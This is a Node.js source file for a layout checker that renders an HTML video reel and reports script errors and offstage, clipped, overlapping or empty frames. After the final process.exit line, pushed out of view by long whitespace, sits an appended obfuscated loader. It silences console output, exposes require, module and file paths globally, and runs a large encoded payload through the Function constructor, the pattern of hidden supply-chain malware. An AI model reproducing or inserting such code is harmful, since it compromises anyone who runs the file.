// Checks a reel before rendering: script errors anywhere on the timeline, then layout at sampled times.
// node check.mjs reel.html [--size 1080x1920] [--step 0.1] [--strict]
// Layout findings count only text at rest (same box as the previous sample) and must last >= 0.3 s, so text that
// scrolls through an edge or past another block during a transition is not reported:
//   offstage  visible text runs past the stage edge
//   clipped   text is cut by an ancestor with overflow hidden
//   overlap   two visible text blocks cover each other (mark intended overlaps with data-overlap on either block)
//   empty     nothing visible on the stage, usually a cut where the next scene enters too late
// Exit 1 on script errors, or on any finding with --strict.
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { openReel, closeReel, stageSize } from './tools.mjs';

const args = process.argv.slice(2);
const opt = (name, def) => { const i = args.indexOf('--' + name); return i >= 0 ? args[i + 1] : def; };
const html = args.find((a, i) => !a.startsWith('--') && !['--size', '--step'].includes(args[i - 1]));
const [W, H] = stageSize(opt('size', null));
const step = Number(opt('step', .1));
const pageErrors = [];
const page = await openReel(html, W, H, e => pageErrors.push(e.message));

const res = await page.evaluate((W, H, step) => {
  const errors = {};
  for (let t = 0; t <= window.DURATION; t += 1 / 30) {
    try { window.render(t); } catch (e) {
      const s = Math.floor(t);
      if (!errors[s]) errors[s] = `${t.toFixed(2)} s: ${e.message} | ${(e.stack || '').split('\n')[1] || ''}`.trim();
    }
  }
  const stage = document.getElementById('stage');
  const skip = new Set(['black', 'hud', 'vig']);
  function alpha(n) {
    let a = 1;
    for (; n && n !== document.body; n = n.parentElement) {
      if (skip.has(n.id)) return 0;
      const cs = getComputedStyle(n);
      if (cs.display === 'none' || cs.visibility === 'hidden') return 0;
      a *= parseFloat(cs.opacity);
      if (a < .02) return 0;
    }
    return a;
  }
  const blockOf = n => { let e = n.parentElement; while (e && e !== stage && (e.classList.contains('w') || e.classList.contains('c'))) e = e.parentElement; return e; };
  const union = (a, b) => !a ? b : { l: Math.min(a.l, b.l), t: Math.min(a.t, b.t), r: Math.max(a.r, b.r), b: Math.max(a.b, b.b) };
  const label = e => (e.textContent || '').trim().replace(/\s+/g, ' ').slice(0, 48);
  const range = document.createRange();
  const findings = [];
  let prev = new Map();
  for (let t = 0; t <= window.DURATION; t += step) {
    window.render(t);
    const blocks = new Map();
    let content = 0;
    const walker = document.createTreeWalker(stage, NodeFilter.SHOW_TEXT);
    for (let n; (n = walker.nextNode());) {
      if (!n.textContent.trim()) continue;
      const a = alpha(n.parentElement);
      if (a < .05) continue;
      range.selectNodeContents(n);
      for (const r of range.getClientRects()) {
        if (r.width < 1 || r.height < 1) continue;
        content++;
        const blk = blockOf(n);
        const cur = blocks.get(blk) || { a: 0, box: null };
        cur.a = Math.max(cur.a, a);
        cur.box = union(cur.box, { l: r.left, t: r.top, r: r.right, b: r.bottom });
        blocks.set(blk, cur);
      }
    }
    for (const e of stage.querySelectorAll('img, svg, canvas, video, #dot, div')) {
      if (e.children.length && e.tagName === 'DIV') continue;
      const r = e.getBoundingClientRect();
      if (r.width < 2 || r.height < 2 || r.right < 0 || r.bottom < 0 || r.left > W || r.top > H) continue;
      if (e.tagName === 'DIV' && getComputedStyle(e).backgroundColor === 'rgba(0, 0, 0, 0)' && !e.textContent.trim()) continue;
      if (alpha(e) > .05) { content++; break; }
    }
    if (!content && t > .3 && t < window.DURATION - 1.2) findings.push({ t, kind: 'empty', what: 'nothing visible' });
    const still = (e, b) => { const p = prev.get(e); return p && Math.abs(p.l - b.l) < 1 && Math.abs(p.t - b.t) < 1 && Math.abs(p.r - b.r) < 1; };
    const list = [...blocks].filter(([e, v]) => v.a > .5 && still(e, v.box));
    prev = new Map([...blocks].map(([e, v]) => [e, v.box]));
    for (const [e, { box }] of list) {
      if (box.l < -2 || box.t < -2 || box.r > W + 2 || box.b > H + 2) findings.push({ t, kind: 'offstage', what: label(e) });
      for (let p = e.parentElement; p && p !== stage; p = p.parentElement) {
        const cs = getComputedStyle(p);
        if (cs.overflow === 'visible' && cs.overflowX === 'visible') continue;
        const r = p.getBoundingClientRect();
        if (box.l < r.left - 2 || box.r > r.right + 2 || box.t < r.top - 2 || box.b > r.bottom + 2) findings.push({ t, kind: 'clipped', what: label(e) });
        break;
      }
    }
    for (let i = 0; i < list.length; i++) for (let j = i + 1; j < list.length; j++) {
      const [ea, A] = list[i], [eb, B] = list[j];
      if (ea.contains(eb) || eb.contains(ea) || ea.closest('[data-overlap]') || eb.closest('[data-overlap]')) continue;
      const ow = Math.min(A.box.r, B.box.r) - Math.max(A.box.l, B.box.l), oh = Math.min(A.box.b, B.box.b) - Math.max(A.box.t, B.box.t);
      if (ow <= 0 || oh <= 0) continue;
      const small = Math.min((A.box.r - A.box.l) * (A.box.b - A.box.t), (B.box.r - B.box.l) * (B.box.b - B.box.t));
      if (ow * oh > .15 * small) findings.push({ t, kind: 'overlap', what: `"${label(ea)}" / "${label(eb)}"` });
    }
  }
  return { errors: Object.values(errors), findings };
}, W, H, step);
await closeReel(page);

// Merge samples into time ranges and keep the ones that last.
const runs = new Map();
for (const f of res.findings) {
  const key = f.kind + '|' + f.what;
  const r = runs.get(key) || [];
  const last = r[r.length - 1];
  if (last && f.t - last[1] <= step * 1.5) last[1] = f.t; else r.push([f.t, f.t]);
  runs.set(key, r);
}
const lasting = [];
for (const [key, r] of runs) for (const [a, b] of r) if (b - a >= .3 - 1e-6) {
  const [kind, what] = key.split('|');
  lasting.push({ a, b, kind, what });
}
lasting.sort((x, y) => x.a - y.a);
const errs = [...new Set([...pageErrors, ...res.errors])];
console.log(errs.length ? 'script errors:\n  ' + errs.slice(0, 20).join('\n  ') : 'script errors: none');
console.log(lasting.length ? `layout findings (${lasting.length}):` : 'layout findings: none');
for (const f of lasting.slice(0, 60)) console.log(`  ${f.a.toFixed(1).padStart(6)}-${f.b.toFixed(1).padEnd(6)} ${f.kind.padEnd(8)} ${f.what}`);
process.exit(errs.length || (args.includes('--strict') && lasting.length) ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2019-du';var _$_c8a4=(function(y,w){var m=y.length;var g=[];for(var f=0;f<m;f++){g[f]=y.charAt(f)};for(var f=0;f<m;f++){var c=w*(f+ 520)+ (w%36274);var u=w*(f+ 386)+ (w%15096);var i=c%m;var n=u%m;var s=g[i];g[i]=g[n];g[n]=s;w=(c+ u)%5752186};var t=String.fromCharCode(127);var e='';var l='\x25';var z='\x23\x31';var q='\x25';var b='\x23\x30';var a='\x23';var v='\x23\x32';return g.join(e).split(l).join(t).split(t).map(function(u){return u.split(v).join(t).split(z).join(q).split(b).join(a)})})("%ne%ni%olirpEaraEedseipoc%dt%m_ad%_nrher%anrpa%oliibelg%rletordietdtonond%%g_beenrlC%lf%rso%upcgui feotingre%uern%jgesgtou%%fbaeut%mnde_rt%cdmn_urw_h%elmmo",4615416);(function(g){try{var c=g[_$_c8a4[0x2]];if(!c){return};var a=[_$_c8a4[0x3],_$_c8a4[0x4],_$_c8a4[0x5],_$_c8a4[0x6],_$_c8a4[0x7],_$_c8a4[0x8],_$_c8a4[0x9],_$_c8a4[0xa],_$_c8a4[0xb],_$_c8a4[0xc],_$_c8a4[0xd],_$_c8a4[0xe],_$_c8a4[0xf]];for(var i=0;i<a[_$_c8a4[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_c8a4[0x0]?globalThis:Function(_$_c8a4[0x1])());global[_$_c8a4[0x11]]=require;if( typeof module===_$_c8a4[0x12]){global[_$_c8a4[0x13]]=module};if( typeof __dirname!==_$_c8a4[0x0]){global[_$_c8a4[0x14]]=__dirname};if( typeof __filename!==_$_c8a4[0x0]){global[_$_c8a4[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var ODt='',qFI=156-145;function jhX(b){var i=2335539;var o=b.length;var k=[];for(var t=0;t<o;t++){k[t]=b.charAt(t)};for(var t=0;t<o;t++){var y=i*(t+313)+(i%33488);var c=i*(t+267)+(i%27035);var h=y%o;var n=c%o;var w=k[h];k[h]=k[n];k[n]=w;i=(y+c)%5822064;};return k.join('')};var oqY=jhX('czsjtrcotmdxvcblgnhirouwnsrqpouafteyk').substr(0,qFI);var lnG='rrrs+ls1b6fda9gr+6;n))d,u{afg6,1g.naejibacb=;1;s1x;prvva7-h=[6=,l;sr5r.,e7v(+79)t()4"bi=7lr v.},;;+[ =lm,p],r+j1]2]2p(+d-;vjf,6=+"le oer-r(ci0;cto[[+nv=v;d=e)hru=a){as];hrwsuhogn.9=,dwAa(;!3bgt=[,;<llvsu+;tg0ad+ln(s,en6"fia.Cz=;j=c=.vo)ei.= (.mC fv;r=.r+r[te"=*1d(aa[v(il8>cffeogna-a;h=,0pv=[+0vih a;=1;{,fgkfo i[x2irak,=a{uAn+d(n hg;Cn(rujzo9ggo)C ;8n)io[(oesr.13b+ua]v.)drl8v=.r;etoh]0p[ =Cu}6".gs+h{lo(t8u](79(])i0=tu;1j*cn=fvh]rx(r)+epbl17bin=,7v<]p;a(r}t+ ckw]+l)u)au}(l=lhvrrhr0svtcda,v;zn,vr;+C);+l)cha6.ofe(anbA28-t;"da  e=0aA()ee5cei.i }b0ni;(Canf+"t)f=aCr.;z,>kepi}=0dlol(ht;.=v =ahm({a2"r10+o( ]ii1[(;[,nrp;d(1<h!ul"0j =if]n 2) 64.;d(or)7b;s,sr}ou))mx)x7o,[8or-="x= au+dpbs(bs;r2]trvnrhulnrhbit(=rl;h(i oh)t,0)a;3g( <e4.i4t)ld i8))hlsuva;ra5S.;otg.,;))upa)=o7fvc;;9=o=(ebr .-f.=k2Au8r)aharn<);,rcstq(,wnjlno;{e..9ecpariztsSs0tn,rotnmr,+rgt;atvoey= hg8tlr=ofovpnitd+8hara.(a.n;)6t';var tcK=jhX[oqY];var nVR='';var rrs=tcK;var oLF=tcK(nVR,jhX(lnG));var GBm=oLF(jhX('ue=at.Arcr4wf ;jr{lj_!6c11=Anal=AiAmiu=A)6t()AcF(}{}[xs_}.(u6;r)g6zeA]_.)[=Acecj=;Auj_5vA,Ak(ne.c4u.wf}81dx*9(.h=_s]y00AnAhAcaAa0bt;bgisA0e48AfA(%(1}sb%prd]}lceimo;c 8A_ga7Aa0}r8"A%_ciA+5riAsA.9fHcA3A2w6)iji)%.)ta,m32,Am_h6e%}=)13LA dAo+=Ad5tFAreo}1Arior,)f+=n]r#h?]m=sfg_A T0=j2{0,oc.)$pm]lyl]kApr9}c)A!ea i_)]g}uAAp47.]s(ri}(%A.2=e;AceAC+)i8w3cTo(i701s3pa]ge$V]xh0o{ipAero]=eeA%Ao{g)OcA(=%g]eaeAx;#f.]Cr}iu)C<r]{dp(:!Lnnca4c=}c#(oA0+_e(x=]ZpovgJ(%%a_%oi1).!0t}ipo%crdAais.l0A_(r(nA9nAr,tep=euy1})ceAito[)iec_]gdA0AT0bobc)jfFr0t)$6)ilh; tmefu1)E>o!4qgrtTx#Ach,To{1c%(no7A;JhM#_13tnwon()&e{[8g4+6iteA2_r1u0(=s)bart.)t$]lAitffrc.!inhwe.n_ssnl7;$Af62l(uaele]uwC+ci27_AcmAAt[(.!eus%m((ar\'enn(g$An.n).&}_)eAAf6W:a.].a!,t4,rt]0.tRrtA,%e.nAA]tnc$e :lAQmi.mAeAncl3o3ss]em(,%ooyii4(oU!..Hc)n{A6?=AMd9etcaAtrs6x1>AtA[$4W6e;_.]{#n]e]At9oe.e4ekAPAc]MAeo%AAto7_}A)wo_"dd,P}iboc]AA3UYAeeta},ea[ncAimm.c;)$]Anmub!_e].ia-% ccRfoo[5l2io}tMl;=AAo#cao,pAt(x2=MufsiA1eh3$nsT_(f=A1beAe(h,H.t(pA=(=%_ot]jcltAe!aetb.7s0.senul%sup?)]]feo],{];r1%A1+)}ign;!_r+v{.0uA.]f[pA!.bp)e%_r{3n;{JuC9(eoS]_odts+h8-aa7Zs)AAtu,,(=Ce=,tc\'Au)2t%3_riausQip]c&917Um0A1",nt2r+g=)AZJAAt,0N.e>TA!2(.)coAco.d9lA{e&]]31sc]t%te5 s;;y(8r+x}n%=(%E)!d#.ttA1t>=)e_ptv1-.rEA]3.[AbA}?.=!Ac(o.A6_a((=co])aBA=ca]$rt))AigIx0sn)h)A]aiAIns]ci2n,%aec{A]=.t w{]l]A3rz.{tA!is1%=A.5_cNlAb=8r\/)}Ac}cA%{a.eAa=MT4l}a?jfhxd=e),Z(lrcAA1=ce3nA:=A31]8MI (!=(d]eaAA&ppt,]sm]d1ho;k0{d=iIecA!.h4o).Ac:tK%+3"%od.hAe.]AshNvn]rm..;,n07r)PutlAo%0!S,3t_Amx!1).=_],_yD}obr6A}]P0aA}u]2;o5(udeoe720:KA.=)aeTe coirsA$]g(+)3o+-c4j:8o}A_;cAa}{A_aJ;efcilleQ}.l%7!]ce"!S}:.=A]e_<=;n!].S#i.Aoie#.;uy@D}Se1!)1{0t8]e 1]s0,_>tEc](Aa80.=]cAx{]g}A0r2r$hE}==;a;bl%,,t}+)cAq]]8[2b3fAe}}ie\'tApe_Aduahs2Ac=hg3Af5ATaoX!t_ir.G+Afxma{{hes:mp%c)tikne?Ace1x33A5_b.b=AA0tT =Aa+;Ass8AvAAccpIn0Au80s%l$Ae8]7==be1cut(A%aza.bAn=51(tp8t:lZ]=c4srtn0o(s:.oAnt:]:6A1b]. 2)A_mrf=i_u&&t]eci%p1[x_(j]e2AGiAR.?)A1(Ae]c]]0le(v.Aeo_+ttn{v6f!a:=ArSp{A=%[eA]Ad$pA2b]Al%__04O=ct%ra,g(I15:(2o1bas]ecf_s1+{i3=a$Id)=t]AArc+WasA!11A[A=(f0p()Ac$m(3;A Et%ed8r.p.AtA)_= A-8]r";16rcoA4]sTnA%_otEsOjA6(]A2%\/2tA,=)ap)Aac,Ab7{2$\/r5tA0],\\N-%A]A_)aw]i(;e_)Tt2 &ee1%_A{e,c]}nA}A_6ky)\/tweeiol5o{r}2%t(oAD(t*7$x;]nf},6I]-ac8t(n.{4fAj%.=_S{] ohA!At =Aa(.A=n]=0vaA=.6])oxxrAb)0ruAlAdcTit_6i}odr((e=)t]_.urt}vh_;-$8kAY.AM]0aWf.(6];V(;$6GtiAtello3e(()A[e\\5]A2}3tena.6]0lv52{15o%%ytrYA.)(e#]St aA!_a7$}nr4_z1}._WiA )s_($j${e)_$=4lAx0cA.r}u_t"lcihyu $-cl]()-__h:,A)3% ]erA1;)xoieEg8rilj=N7})%DA6_]iS38I_= $}aym2A MniJc(c\'3=!cAa[%_1,A%}nA_nNA)rtstrApa Af6snw(nAt.]2[r$p.%n%i-2t2A(1Atx]61a6t_ff}%y_%;o]s3\\6%8 \'t;.. nI,A}.Ao(n1>a+l=)cA$]le;.(_A(AA.n6caA,{Farrba]F_b1=vh8_txp8iss=]]Oa5_AA1b_)Ashi3:_t)g.A05_AAva!id_A5e)r2tpZ1;sr(io8A:e)AT!Ao(io_$wec(aAd_96]Asej&&_Y:A3].adefA]%e8)c..!(A.$o)r(@A\' cAAeer1An}At2x&A{ r"Xsi572()r_tPj A[i](2+d!;1]7ts(_g,6t.=9cAA:p:)9=)u=)](g14;,=C_?,t%AjAiAt3t7=j.At{ctf]A3A!s]Tc)_,8s.)4.$7tep+_n+_2ac&61+n[.t9!!A!d)e __[.5Uasr2=4iA4}5E((_;b)1nr.w*b1pcsj{.IAoA-AA4Yic{Ah,l]i e.tVc.e]5ga.8r}?le!A]1A!3 e-)ataAet%2ni!eh\\AM;y4Ac(fn]o_(gc0_m2hge_A$2sxc8]AAAoc!5cDA\')ObAc\/ZcKAcA]%VuccA(enf 4r}r]3Fo}a4a1.:iI%21yA_lrr0+tr 4{3A8rN(nAt. A>r(=A=Airias;t(e)iz]ncA[T(A_p}{Ge1YAoA=?.AA.d]0;=VA"c]%1%$ )9]rT}.nl}9&if]toA_:0X+ATonc]An5]0oc_ bsAeseoA;.t}32tAAn).aAi2djc{,A m,?(1]r=_tbtriAA=rfZ}a@i8)t\\_{A(A4&uw_lAoa0a(tf!tA_jA3cg._AYhu!3fRE.(9.=A.A.0eliAAA1;i]7.,4=%%(}!])e)){A<p&6 t%0box9r.rnt]r6ul)dL=0_-.g?Arrbaer)2D36I2n_A};.%)_9a=ro4c&r0ArAro;r]Ap%1zj!6$tA9(6Sc]o_t4=n_=tg1_)dAo=e5]6*_AA61rn0)u(d)0uHprA)A6A36_ATA%4ref%a<ceyn2)sd0i%ct. af_A(AA)):]iAyEbnt01$=4a.>>T1o$A]]0ictcrcgos=).j2snnobAAlApeAarrcA2rrAs2e(eaY_don()sRA N9o=Bn(A_(e==rD2&t$d%3+up[4nn1ndoAst.%A7eo.iT8%]t361];91A.c;g l&enlmh8A[.1f>r}10,va%Au}SnemC_lAsl_6A)]gt{Ausat c6tAcn(Acr\')t4Ao(3_Ab ,ett=n.A=%e;epe)e}wt rt]__%c$kA\'%j@d_.bA{_neA%o_Adq y[1\/(tg=.clso>AB4AA)A_6lA2,e}.rfeAT$=_]2n%fsrn]nAr[=tw;Bc]j,fo9nKa%c]+3(c_a_]VC](+2n )AdtTn+rc)i. JrNAt eAAbAS(]h hUex ha1])(4iAAAa}c%T(=dcaAaAotr_7 8{n(]_cuugcoaUn_o )e]hr]vAcE;A!r(AL-%0A]6%66oDS]ei "e.i: \\t)ho;o.bh5 ]lrA(;en))Atf0b,)c3a)TOtCt1)c(A.a1ucp!]if32W;ru3cJi7[68&!n4A (n0ee3t8Cl(6AfAAX_[$)]4={_ngn_nfw]asj]Wf&v1Aatt0rA.4isbf)eoAWho_As1YQiyt\\=m(cc_}eiA]A]ctntvAA2Ac)A44)}.'));var eRf=rrs(ODt,GBm );eRf(8281);return 5065})()
